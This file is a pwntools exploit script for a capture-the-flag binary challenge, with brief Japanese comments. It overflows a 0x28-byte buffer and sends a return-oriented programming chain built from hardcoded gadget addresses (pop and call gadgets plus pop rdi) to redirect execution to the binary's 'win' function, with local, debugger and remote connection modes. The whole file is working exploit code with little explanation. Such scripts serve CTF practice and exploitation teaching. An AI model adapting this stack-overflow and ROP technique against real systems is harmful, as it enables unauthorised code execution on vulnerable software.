#!/usr/bin/env python3

from pwn import *

exe = ELF("./chal2_patched")

context.log_level = 'debug'
context.binary = exe
context.terminal = ['tmux', 'splitw', '-h']
host = 'addr'
port = 1337

gdbscript = '''
b *main+116
c
'''


def conn():
    match args.TYPE:
        case 'REMOTE':
            r = remote(host, port)
        case 'DBG':
            r = gdb.debug([exe.path], gdbscript)
        case _:
            r = process([exe.path])

    return r

# ediになっているから8バイトのチェッカーに入りきらずにエラーが起こる。
def main():
    r=conn()
    pop_rbx_rbp_r12_r15 = 0x40139a 
    call_by_name = 0x401380 #引数に代入するためのガジェット
    ret = 0x4013b4 #
    pop_rdi_ret = 0x4013a3
    rsp_8 = 0x004013c0 #スタックに積まれたaddを無視する、rspから+8

    rop  = pack(pop_rbx_rbp_r12_r15)
    rop += pack(0)                   # rbx
    rop += pack(0xdeadbeef)          # rbp
    rop += pack(0xcafecafecafecafe)              # r12
    rop += pack(0x1337133713371337)              # r13
    rop += pack(0xc0dec0dec0dec0de)              # r14
    rop += pack(exe.sym['name'])     # r15
    rop += pack(ret)                 # ret
    rop += pack(call_by_name)
    rop += pack(pop_rdi_ret)
    rop += pack(0xcafecafecafecafe)
    rop += pack(exe.sym['win'])

    r.sendlineafter(b"name> ", pack(rsp_8))
    r.sendlineafter(b"input> ", b'a' * 0x28 + rop)

    r.interactive()


if __name__ == "__main__":
    main()
